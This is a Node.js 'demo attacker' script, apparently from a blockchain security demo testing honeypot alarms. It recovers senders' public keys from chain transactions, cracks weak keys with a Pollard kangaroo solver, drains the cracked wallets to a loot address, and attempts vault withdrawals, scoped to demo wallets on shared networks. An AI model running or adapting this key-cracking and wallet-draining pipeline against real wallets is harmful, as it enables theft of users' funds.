#!/usr/bin/env node
// DEMO ATTACKER: a silent adversary who can solve the discrete log of any EXPOSED public key within its
// capability. No key files, no shortcuts: it works only from public chain data, like a real attacker would.
//
//   1. Scan blocks for signed transactions and recover every sender's public key from its signature.
//   2. Keep wallets that still hold value (plain EOAs, no code).
//   3. Attack ALL of them at once with a multi-target Pollard kangaroo (one tame herd shared by every target).
//      Its "capability" is keys below 2^ATTACK_BITS: in this scaled-down demo world a laptop plays the quantum
//      computer, so the demo wallets have weak keys; full-strength keys (e.g. the MPC honeypots, the deployer)
//      simply never fall.
//   4. Drain each wallet the moment its key is recovered, checking the alarm between moves.
//   5. Go for GuardedVault positions owned by cracked keys.
//
// The attacker cannot tell honeypots from victims. Whatever the order, draining a honeypot trips the alarm.
// Expected outcome: some exposed wallets are lost (plain EOAs have no protection: that is why layer 5 exists),
// the trap fires, AlarmHub goes RED and the vault position is frozen. "It took the wallets, not the vault."
//
// usage: node attacker/attacker.mjs [--bits 40] [--from-block N] [--to-block N] [--timeout-ms 8000] [--min-balance 1]
import { execFileSync, spawn } from 'node:child_process';
import { existsSync, writeFileSync, mkdtempSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { formatEther, parseEther, keccak256, serializeTransaction, recoverPublicKey, getAddress, zeroAddress } from 'viem';
import { privateKeyToAccount, generatePrivateKey } from 'viem/accounts';
import { publicClient, walletFor, loadDeployment, abi, GAS, log, chain, revertReason, waitBlocks, ROOT, NETWORK, scanBlocks } from '../lib/config.mjs';

const args = process.argv.slice(2);
const opt = (n, d) => (args.includes(n) ? args[args.indexOf(n) + 1] : d);
const dep = loadDeployment();
const BITS = Number(opt('--bits', String(dep.weakBits ?? 40)));
const FROM = BigInt(opt('--from-block', String(NETWORK === 'local' ? dep.deployBlock ?? 0 : dep.worldStartBlock ?? dep.deployBlock)));
// SAFETY on shared networks: the demo attacker only ever targets wallets of OUR demo world (funded by the
// deployer), never a stranger's wallet, even a weak one. On the private local chain everything is ours.
const SCOPED = NETWORK !== 'local' && !args.includes('--unscoped-local-only');
const TIMEOUT_MS = Number(opt('--timeout-ms', '8000'));
const MIN_BALANCE = parseEther(opt('--min-balance', NETWORK === 'local' ? '1' : '0.01'));
const vaultAbi = abi('GuardedVault');
const hubAbi = abi('AlarmHub');
const LEVEL = ['NONE', 'YELLOW', 'RED'];
const BIN = join(ROOT, 'scripts/kangaroo/target/release/kangaroo');
const loot = privateKeyToAccount(generatePrivateKey()).address; // attacker's cold wallet

const level = async () => LEVEL[await publicClient.readContract({ address: dep.AlarmHub, abi: hubAbi, functionName: 'level', args: [0] })];

/** Public key of a transaction's sender, from its signature (what anyone can do with chain data). */
async function senderPublicKey(tx) {
  const base = { chainId: tx.chainId, nonce: tx.nonce, gas: tx.gas, to: tx.to ?? undefined, value: tx.value, data: tx.input };
  let unsigned;
  if (tx.type === 'eip1559') unsigned = { ...base, type: 'eip1559', maxFeePerGas: tx.maxFeePerGas, maxPriorityFeePerGas: tx.maxPriorityFeePerGas, accessList: tx.accessList };
  else if (tx.type === 'eip2930') unsigned = { ...base, type: 'eip2930', gasPrice: tx.gasPrice, accessList: tx.accessList };
  else if (tx.type === 'legacy') unsigned = { ...base, type: 'legacy', gasPrice: tx.gasPrice, chainId: tx.v >= 35n ? tx.chainId : undefined };
  else return null; // EIP-7702 etc.: not needed for this demo
  const hash = keccak256(serializeTransaction(unsigned));
  const pub = await recoverPublicKey({ hash, signature: { r: tx.r, s: tx.s, yParity: tx.yParity ?? (Number(tx.v) % 2 === 0 ? 1 : 0) } });
  // sanity: the recovered key must hash to the sender address
  if (getAddress('0x' + keccak256('0x' + pub.slice(4)).slice(-40)) !== getAddress(tx.from)) return null;
  return pub;
}

async function scanExposedKeys() {
  const latest = opt('--to-block', null) !== null ? BigInt(opt('--to-block')) : await publicClient.getBlockNumber();
  const keys = new Map(); // address -> uncompressed pubkey
  const ours = new Set(); // addresses funded by the demo deployer
  const deployer = dep.deployer ? getAddress(dep.deployer) : null;
  await scanBlocks(FROM, latest, async (block) => {
    for (const tx of block.transactions) {
      const from = getAddress(tx.from);
      if (deployer && from === deployer && tx.to && tx.value > 0n) ours.add(getAddress(tx.to));
      if (keys.has(from)) continue;
      const pub = await senderPublicKey(tx);
      if (pub) keys.set(from, pub);
    }
  });
  if (SCOPED) for (const a of [...keys.keys()]) if (!ours.has(a)) keys.delete(a);
  return { keys, latest };
}

async function drain(privateKey) {
  const acct = privateKeyToAccount(privateKey);
  const bal = await publicClient.getBalance({ address: acct.address });
  const fees = await publicClient.estimateFeesPerGas();
  // Monad charges gas_limit * price and enforces a reserve; leave a margin
  const value = bal - GAS.transfer * fees.maxFeePerGas * 2n - parseEther('0.0001');
  if (value <= 0n) return null;
  const hash = await walletFor(acct).sendTransaction({
    chain, account: acct, to: loot, value, gas: GAS.transfer, maxFeePerGas: fees.maxFeePerGas, maxPriorityFeePerGas: fees.maxPriorityFeePerGas,
  });
  const r = await publicClient.waitForTransactionReceipt({ hash });
  return { value, block: r.blockNumber };
}

async function tryVault(addr, privateKey) {
  const amount = await publicClient.readContract({ address: dep.GuardedVault, abi: vaultAbi, functionName: 'balanceOf', args: [addr, zeroAddress] });
  if (amount === 0n) return;
  const w = walletFor(privateKeyToAccount(privateKey));
  log('ATTACKER', `${addr} also owns ${formatEther(amount)} MON in GuardedVault — withdrawing with the cracked ECDSA key…`);
  try {
    await publicClient.simulateContract({ account: w.account, address: dep.GuardedVault, abi: vaultAbi, functionName: 'withdraw', args: [zeroAddress, amount, loot] });
    const hash = await w.writeContract({ chain, account: w.account, address: dep.GuardedVault, abi: vaultAbi, functionName: 'withdraw', args: [zeroAddress, amount, loot], gas: GAS.withdraw });
    await publicClient.waitForTransactionReceipt({ hash });
    log('ATTACKER', `  vault withdrawal SUCCEEDED`);
    return amount;
  } catch (e) {
    log('ATTACKER', `  vault withdrawal REVERTED: ${await revertReason(e)}`);
    return 0n;
  }
}

async function main() {
  if (!existsSync(BIN)) execFileSync('cargo', ['build', '--release'], { cwd: join(ROOT, 'scripts/kangaroo'), stdio: 'inherit' });
  log('ATTACKER', `online. capability: discrete logs below 2^${BITS}. loot -> ${loot}. SECP256K1 alarm: ${await level()}`);
  const { keys, latest } = await scanExposedKeys();
  const targets = [];
  for (const [address, pub] of keys) {
    const [bal, code] = await Promise.all([publicClient.getBalance({ address }), publicClient.getCode({ address })]);
    if (bal >= MIN_BALANCE && (!code || code === '0x')) targets.push({ address, pub, bal });
  }
  targets.sort((a, b) => (b.bal > a.bal ? 1 : -1));
  log('ATTACKER', `scanned blocks ${FROM}..${latest}${SCOPED ? ' (scoped to the demo world: wallets funded by the deployer)' : ''}: ${keys.size} public keys exposed, ${targets.length} still hold >= ${formatEther(MIN_BALANCE)} MON`);
  for (const t of targets) log('ATTACKER', `  target ${t.address}  ${formatEther(t.bal)} MON`);

  const dir = mkdtempSync(join(tmpdir(), 'kanarya-attack-'));
  const pubsFile = join(dir, 'pubs.txt');
  writeFileSync(pubsFile, targets.map((t) => t.pub).join('\n'));
  log('ATTACKER', `running multi-target kangaroo on all ${targets.length} keys at once (budget ${TIMEOUT_MS} ms)…`);

  const t0 = Date.now();
  const solver = spawn(BIN, ['--pubs', pubsFile, '--bits', String(BITS), '--timeout-ms', String(TIMEOUT_MS)], { stdio: ['ignore', 'pipe', 'ignore'] });
  const cracked = [];
  let queue = Promise.resolve();
  let stolen = 0n;
  let drained = 0;
  let red = false;
  let buf = '';
  solver.stdout.on('data', (chunk) => {
    buf += chunk.toString();
    let nl;
    while ((nl = buf.indexOf('\n')) >= 0) {
      const line = buf.slice(0, nl).trim();
      buf = buf.slice(nl + 1);
      if (!line) continue;
      const [idx, key] = line.split(',');
      const t = targets[Number(idx)];
      const acct = privateKeyToAccount(key);
      if (acct.address !== t.address) continue; // never happens: the solver verifies k*G == Q
      cracked.push({ ...t, key });
      log('ATTACKER', `CRACKED ${t.address} after ${((Date.now() - t0) / 1000).toFixed(2)}s (k < 2^${BITS})`);
      // drain sequentially, in the order keys fall
      queue = queue.then(async () => {
        log('ATTACKER', `draining ${t.address}…`);
        const res = await drain(key);
        if (!res) return;
        stolen += res.value;
        drained++;
        log('ATTACKER', `  drained ${formatEther(res.value)} MON in block ${res.block}`);
        await waitBlocks(res.block, 2); // a careful attacker watches the alarm between moves
        const lv = await level();
        if (lv === 'RED' && !red) {
          red = true;
          log('ATTACKER', `  !!! SECP256K1 alarm is RED — one of those wallets was a honeypot. Protocols are freezing.`);
        }
      });
    }
  });
  await new Promise((r) => solver.on('exit', r));
  await queue;
  const secs = ((Date.now() - t0) / 1000).toFixed(1);
  log('ATTACKER', `kangaroo finished after ${secs}s: ${cracked.length} of ${targets.length} keys recovered; the rest are out of reach (full-strength).`);

  // the real prize: vault positions of cracked owners
  for (const c of cracked) await tryVault(c.address, c.key);

  const lv = await level();
  log('ATTACKER', `result: ${drained} wallets drained, ${formatEther(stolen)} MON (the honeypot's coins were the price of the alarm). Alarm: ${lv}.`);
  log('ATTACKER', lv === 'RED' ? `"It took the exposed wallets. It could not take the vault."` : `alarm did not fire (no honeypot among the cracked wallets)`);
}

main().catch((e) => {
  console.error(e);
  process.exit(1);
});
